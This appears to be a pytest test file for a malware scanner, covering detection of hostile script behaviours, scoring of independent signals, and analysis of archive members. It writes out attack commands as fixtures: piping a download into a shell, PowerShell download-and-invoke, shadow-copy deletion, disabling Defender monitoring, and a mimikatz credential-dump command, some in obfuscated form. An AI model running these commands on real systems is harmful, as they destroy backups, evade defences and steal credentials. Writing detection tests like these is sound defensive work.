"""Phase 3B item 3: script behaviour signals, the two-independent-signals rule, archive members
judged one at a time, and archive recency. Inert text only: nothing here runs."""
from __future__ import annotations

import io
import os
import time
import zipfile
from pathlib import Path

import pytest

from sentinel.scanner import behavior as B
from sentinel.scanner import checks
from sentinel.scanner.checks import BEHAVIOR, CONTENT, RECENCY, Finding, gate_score, independent_signals


def j(*p: str) -> str:
    return "".join(p)


def kinds(name: str, text: str) -> set[str]:
    return {f.info["behavior"] for f in B.analyse(name, text.encode())}


DL = j("(New-Object Net.", "WebClient).", "Download", "String('http://example.invalid')")
IEX = j("Invoke-", "Expression")


@pytest.mark.parametrize("name,text,expected", [
    ("a.ps1", f"{IEX} {DL}", {"download_execute"}),
    ("a.ps1", DL, set()),  # download alone is not a behaviour
    ("a.sh", "curl -s https://example.invalid/x | sh", {"download_execute"}),
    ("a.bat", j("power", "shell -e ") + "A" * 60, {"encoded_launch"}),
    ("a.bat", j("power", "shell -e short"), set()),
    ("a.cmd", j("vss", "admin delete shadows /all"), {"backup_deletion"}),
    ("a.cmd", j("vss", "admin list shadows"), set()),
    ("a.bat", j("sch", "tasks /create /tn x /tr y"), {"persistence"}),
    ("a.ps1", j("Set-", "MpPreference -DisableRealtimeMonitoring $true"), {"defense_evasion"}),
    ("a.ps1", j("sekur", "lsa::logonpasswords"), {"credential_theft"}),
    ("a.js", "const m = re.exec(s);", set()),  # RegExp.exec is not running a program
    ("a.sh", "crontab -l", set()),
])
def test_behaviours(name, text, expected):
    assert kinds(name, text) == expected


def test_trivial_obfuscation_is_removed():
    assert kinds("a.bat", j("v^s^s", "admin del^ete sha^dows")) == {"backup_deletion"}
    assert kinds("a.ps1", j("Inv`oke-Ex", "pression ") + "('Down'+'loadString')" + " Net.WebClient") \
        == {"download_execute"}
    utf16 = ("\ufeff" + j("vss", "admin delete shadows")).encode("utf-16-le")
    assert {f.info["behavior"] for f in B.analyse("a.ps1", utf16)} == {"backup_deletion"}


def test_only_scripts_are_analysed():
    text = j("vss", "admin delete shadows")
    assert kinds("notes.md", text) == set() and kinds("code.py", text) == set()
    assert {f.info["behavior"] for f in B.analyse("noext", ("#!/bin/sh\n" + text).encode())} == {"backup_deletion"}
    assert B.analyse("a.ps1", b"\x00\x01" * 500) == []  # binary


def beh(kind: str) -> Finding:
    return Finding(f"behavior:{kind}", B.SCORE_BEHAVIOR, kind, BEHAVIOR, info={"behavior": kind})


def yara(tier: str, fam: str, pts: int = 40) -> Finding:
    return Finding(f"yara:{fam}", pts, fam, CONTENT, info={"tier": tier, "family": fam})


def test_two_independent_strong_signals_are_decisive():
    assert gate_score([beh("persistence"), beh("download_execute")], 70) == (70, None)
    assert gate_score([yara("suspicious", "a"), beh("backup_deletion")], 70) == (75, None)
    # one source only: still capped below the threshold
    score, note = gate_score([yara("suspicious", "a"), yara("suspicious", "b", 45)], 70)
    assert score == 69 and note
    assert independent_signals([yara("suspicious", "a"), yara("suspicious", "b")]) == ["yara"]
    # weak signals never count as strong ones
    assert independent_signals([Finding("double_extension", 60, "x", "name"),
                                Finding("recent_executable", 20, "x", RECENCY)]) == []
    assert independent_signals([yara("informational", "i", 0), beh("persistence")]) == ["behavior:persistence"]


def test_recent_delivery_applies_only_to_fresh_archives_with_an_executable():
    marker = Finding("archive:executable_member", 0, "x", "info", info={"member": "a.zip!/run.exe"})
    now = time.time()
    f = checks.check_recent_delivery([marker], now - 3600, 7, now)
    assert f is not None and f.category == RECENCY and "run.exe" in f.reason
    assert checks.check_recent_delivery([marker], now - 30 * 86400, 7, now) is None
    assert checks.check_recent_delivery([], now, 7, now) is None


def _zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for n, d in members.items():
            zf.writestr(n, d)
    return buf.getvalue()


@pytest.fixture
def scanner(cfg):
    from sentinel.core import build_scanner

    cfg.scanner.odd_locations = []
    return build_scanner(cfg, use_cache=False, workers=0)


def test_archive_signals_from_different_members_do_not_add_up(scanner, tmp_path: Path):
    # Two members, each with ONE different behaviour: two weak files, not one strong archive.
    p = tmp_path / "two.zip"
    p.write_bytes(_zip({"a.bat": j("sch", "tasks /create /tn x /tr y").encode(),
                        "b.ps1": j("Set-", "MpPreference -DisableRealtimeMonitoring $true").encode()}))
    [r] = scanner.scan(p)
    assert len(independent_signals(r.findings)) == 1 and r.score < 70
    assert any(f.check == "archive_other_members" for f in r.findings)
    # The same two behaviours in ONE member are decisive, inside an archive as on disk.
    q = tmp_path / "one.zip"
    q.write_bytes(_zip({"a.bat": (j("sch", "tasks /create /tn x /tr y\n") +
                                  j("vss", "admin delete shadows /all")).encode()}))
    [r] = scanner.scan(q)
    assert r.score >= 70 and any("[combined]" in x for x in r.reasons)


def test_old_archive_with_a_disguised_exe_is_flagged_not_quarantined(scanner, tmp_path: Path):
    p = tmp_path / "mail.zip"
    p.write_bytes(_zip({"invoice.pdf.exe": b"MZ" + b"\x00" * 200}))
    old = time.time() - 60 * 86400
    os.utime(p, (old, old))
    [r] = scanner.scan(p)
    assert 0 < r.score < 70 and not any(f.check == "recent_executable" for f in r.findings)


def test_behavior_module_source_matches_no_rule(scanner):
    """The analyser's own source must not look like a threat to the scanner (FP gate)."""
    [r] = scanner.scan(Path(B.__file__))
    assert not [f for f in r.findings if f.points > 0 and f.category != RECENCY], r.findings
